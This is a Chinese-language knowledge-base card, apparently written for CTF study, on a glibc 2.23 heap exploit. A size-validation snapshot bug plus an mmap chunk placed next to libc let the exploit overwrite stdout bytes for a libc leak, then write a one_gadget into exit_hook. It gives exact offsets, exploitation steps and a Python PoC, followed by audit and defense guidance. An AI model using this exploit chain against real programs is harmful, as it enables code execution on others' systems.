---
id: binary-pwn-heap-mmap-near-libc-size-snapshot-stdout-leak-exit-hook
title: size 校验前快照成越界偏移 + malloc 大块 mmap 紧邻 libc：字节覆写 stdout 泄露，3 字节写 exit_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: mmap-near-libc-size-snapshot-stdout-leak-exit-hook-3byte
tags:
- pwn
- heap
- glibc-2.23
- mmap
- stdout
- io-file
- libc-leak
- exit-hook
- rtld-global
- one-gadget
- arbitrary-write
- partial-overwrite
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1105
  verified_at: '2026-12-13T02:23:51+08:00'
  notes: 已对照原文全文与9图核对：反编译 size_4 快照与两处偏移写、vmmap 大块紧邻 libc、stdout+1 改 flags 与 +0x20 改 write_base、exit_hook 偏移与 og 均与原文及 exp 一致；glibc 2.23 仅为原文目标环境（非受影响区间），affected_versions 已按规则清空并在正文保留环境说明；未本机复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-mmap-near-libc-size-snapshot-stdout-leak-exit-hook/
draft: false
kb_aliases:
- size 校验前快照
- size_4 越界偏移
- mmap 大块邻近 libc
- stdout 字节级覆写泄露
- _IO_write_base 低字节泄露
- 三字节写 exit_hook
- validation-order size snapshot out-of-bounds offset
---

## 一句话结论

程序先把首次输入的 size 拷进临时变量 `size_4`、再在 `while` 循环里重新读取并校验 size，校验只更新 `size` 不更新 `size_4`；于是可以用超限初值当越界偏移、用合法大小 `malloc` 出一块直接映射在 libc 正下方的 mmap 大块，两次相距 31 字节的 1 字节写就可把 `_IO_2_1_stdout_` 的 `_flags` 改成 0xfbad1887、把 `_IO_write_base` 低字节改到该字段自身，下一次 `puts` 把 stdout 结构体里的 libc 指针打进输出泄露基址；随后利用函数尾部“读 8 字节地址进栈变量、再向该地址写 3 字节”的原语，把 `_rtld_global` 里的退出钩子低 3 字节改成 one_gadget，进程 `exit()` 时即 getshell。

## 原理

- **校验顺序 bug**：反编译逻辑等价于 `size_4 = size; while (size > 0x400000) { puts("Too big!"); scanf("%u", &size); } v4 = malloc(size);`。超限的第一次输入被循环拒绝，但它已经保存在 `size_4`；循环重试只改 `size`。之后 `v4 = malloc(size)` 用校验后的合法值，而 `read(0, &v4[size_4], 1)` 与 `read(0, &v4[size_4 + 31], 1)` 用未校验的快照值，形成“小分配 + 任意大偏移”的两处 1 字节写，偏移相差 31。
- **mmap 块贴住 libc**：请求 0x220000 超过 mmap 阈值，glibc 直接 mmap 一块约 0x221000 的匿名映射；内核放置新映射时落在已有 libc 映射正下方。该块的用户指针 = 映射起点 + 0x10 = `libc_base - (0x221000 - 0x10)` = `libc_base - 0x220ff0`。把被拒绝的初值 `size_4 = 0x5e6611` 代入：`v4 + size_4 = libc_base + (0x5e6611 - 0x220ff0) = libc_base + 0x3c5621`；libc 2.23 中 `_IO_2_1_stdout_ = libc_base + 0x3c5620`，因此第一个写点正好是 stdout 结构体 +1（`_flags` 的第 2 个字节），第二个写点 `+31` 正好是 stdout+0x20，即 `_IO_write_base` 字段本身。
- **改 stdout 制造泄露**：stdout+1 写 `0x18` 把 `_flags` 从 0xfbad2887 改成 0xfbad1887（与常见 0xfbad1800 同族：清掉 `_IO_IS_FILEBUF`、置上 `_IO_IS_APPENDING`，使后续写走 `_IO_do_write`）；stdout+0x20 写 `0x40` 把 `_IO_write_base` 的最低字节改成 0x40，使其指回 stdout 结构体自身（该 libc 中原缓冲区地址低字节为 0x60 一类值）。下一次 `puts`/`printf` 触发 `_IO_do_write(f, write_base, write_ptr - write_base)`，输出窗口从 `_IO_write_base` 开始；窗口开头就是该字段自身的新值 `&stdout + 0x20`，脚本取第一个以 `\x7f` 结尾的 6 字节指针，按 `libc_base = leak - _IO_2_1_stdout_ - 0x20` 得基址（即泄露值等于 `libc_base + 0x3c5620 + 0x20`）。
- **3 字节任意写原语**：函数结尾先 `read(0, &buf, 8)`（`buf` 是栈上的 `void *` 变量，内容完全可控），再 `read(0, buf, 3)`——把用户给的 8 字节当地址、写入 3 字节，等价于 3 字节任意地址写。
- **exit_hook 劫持**：glibc < 2.34 中 `exit()` → `__run_exit_handlers` → `_dl_fini`，后者经 `_rtld_global` 中的 `_dl_rtld_lock_recursive` / `_dl_rtld_unlock_recursive` 函数指针做间接调用。libc 2.23 下 `exit_hook = libc_base + 0x5f0040 + 3848`。目标指针与 one_gadget（示例 0xf1247）同在 libc 映射内，高 5 字节一致，只需写低 3 字节 `47 12 0f` 即可把 hook 改成 one_gadget；函数返回、main 返回后 `exit()` 触发 `_dl_fini` 拿 shell。
- **为什么相对偏移可硬编码**：mmap 匿名映射的位置关系由内核 mmap_base 与已有库映射决定，在固定加载环境下稳定；大块请求必然 mmap，且 libc 偏移随附件固定，因此“块内偏移 = stdout 地址 - 块用户指针”可以按 libc 版本算出来。换环境（不同 libc/加载顺序）需重新校准，或先泄露映射地址再计算。

## 触发条件

- 程序把 size 先赋值给临时变量、随后在校验循环里重新读取 size（校验前快照），后续读写仍使用快照值做偏移/长度；
- `malloc` 接受用户 size 且允许达到 mmap 阈值以上的大块（本例上限 0x400000，仍大于 mmap 阈值），能造出紧邻 libc 的匿名映射；
- 目标 libc 版本已知（stdout、exit_hook、one_gadget 偏移按 2.23 校准；其他版本需重新测量）；
- 程序尾部存在“读入指针再向该指针写少量字节”的原语（本例 3 字节），或另有可被 3 字节改写的常驻函数指针；
- 程序走 `exit()` 正常退出以触发 `_dl_fini`（one_gadget 约束需在退出时满足）。

## 利用步骤

1. 第一次 `Size` 提交超限值（如 0x5e6611）：被 `Too big!` 拒绝，但已存入 `size_4`。
2. 第二次 `Size` 提交合法值（如 0x220000）：`malloc` 走 mmap，块落在 libc 映射正下方。
3. `Data` 阶段按提示先写 1 字节 `0x18`（落到 `v4 + size_4 = stdout+1`，改 `_flags`），再写 1 字节 `0x40`（落到 `v4 + size_4 + 31 = stdout+0x20`，改 `_IO_write_base` 最低字节）。
4. 程序继续 `puts("OK")` / `puts("Now getshell!")` 触发 stdout flush；从输出中取第一个以 `\x7f` 结尾的指针，按 `libc_base = leak - _IO_2_1_stdout_ - 0x20` 计算基址。
5. 计算 `exit_hook = libc_base + 0x5f0040 + 3848` 和 one_gadget（如 `libc_base + 0xf1247`）。
6. 在 `Now getshell!` 之后提交 8 字节 `p64(exit_hook)`（被读进栈变量 `buf`），再提交 one_gadget 的低 3 字节（被写到 `exit_hook`）。
7. 函数返回、main 返回触发 `exit()`，`_dl_fini` 调用被改写的 rtld 锁函数指针，跳转 one_gadget。

## PoC

```python
# 偏移按附件 libc-2.23 校准；未在本机复跑
sla(b"Size:\n", str(0x5e6611))    # 超限：只保存进 size_4，被 while 拒绝
sla(b"Size:\n", str(0x220000))    # 合法：malloc(mmap)，映射落在 libc 正下方
sa(b"Data:", b"\x18")             # v4+size_4      = stdout+1    -> _flags = 0xfbad1887
s(b"\x40")                        # v4+size_4+31   = stdout+0x20 -> _IO_write_base 低字节

libc_base = u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00")) \
            - libc.sym["_IO_2_1_stdout_"] - 0x20
exit_hook = libc_base + 0x5f0040 + 3848
og = libc_base + 0xf1247

sa(b"Now getshell!\n", p64(exit_hook))   # read(0, &buf, 8)
s(p64(og)[:3])                           # read(0, buf, 3) -> exit_hook 低 3 字节
# 程序返回并 exit -> _dl_fini -> one_gadget
```

## 变体与关联

- **布局变体**：若目标环境的 mmap 与 libc 相对位置不稳定，可改用负 size/超大块先泄露映射地址（映射紧邻 libc 便于换算）再定位 stdout，见 [[binary-pwn-heap-exit-hook-onegadget-negative-size-arbitrary-write]]；也可先读 libc 内某个可打印指针反向推算。
- **泄露变体**：常见 stdout 泄露是用任意分配/部分覆写把 `_flags=0xfbad1800`、清读指针并把 `_IO_write_base` 最低字节前移（见 [[binary-pwn-heap-stdout-partial-overwrite-libc-leak]]）；本卡不需要任意分配能力，只要“小分配 + 大偏移”的 1 字节写即可把 `_IO_write_base` 改到字段自身形成自引用指针。
- **exit_hook 变体**：8 字节写、逐字节写、格式化字符串写等实现见 [[binary-pwn-format-string-exit-hook-rtld-global]] 与 [[binary-pwn-heap-exit-hook-onegadget-negative-size-arbitrary-write]]；本卡写原语只有 3 字节，依赖 one_gadget 与目标指针高字节一致，且 one_gadget 约束在 exit 路径上满足。
- **原语复用**：校验前快照 bug 可以推广——只要“临时变量保存未校验值、校验后只用新值分配”，而后续索引/偏移仍用快照值，就能在小分配上制造大范围越界；配合 mmap 邻近映射即可把越界偏移直接打到 libc/ld 内部。
- **防护边界**：glibc ≥ 2.34 移除该退出钩子路径；FILE 结构加固/校验会让 stdout 覆写失败；若 mmap 与 libc 不再相邻或 ASLR 布局变化，固定偏移失效，需要额外的地址泄露。

## 检测与防御

- **代码审计**：检查“先保存 size 到临时变量，再在 while/if 循环里重新 `scanf` 校验”的写法——校验必须对最终用于 `malloc` 和偏移的同一变量进行，循环后应重新绑定快照值；`read(0, &v4[size], n)` 这类用用户 size 做偏移的写法应做上界校验。
- **原语收敛**：`read(0, &buf, 8)` 读入指针后立刻 `read(0, buf, n)` 等于任意地址写，应改为从服务端分配的白名单地址或禁用该分支。
- **版本与结构加固**：升级 glibc ≥ 2.34 消除 `_rtld_global` 退出钩子；高版本 FILE vtable 校验/结构保护可阻止 stdout 字段篡改；对动态 mmap 大块与库映射的相邻布局做随机化可提高固定偏移利用门槛。
- **检测线索**：同一进程先出现超限重试（Too big）再成功大块分配；mmap 区域紧贴 libc；stdout `_flags` 变成 0xfbad1887 一类、`_IO_write_base` 低字节异常；`_rtld_global` 的锁函数指针被改写后进程随即退出。
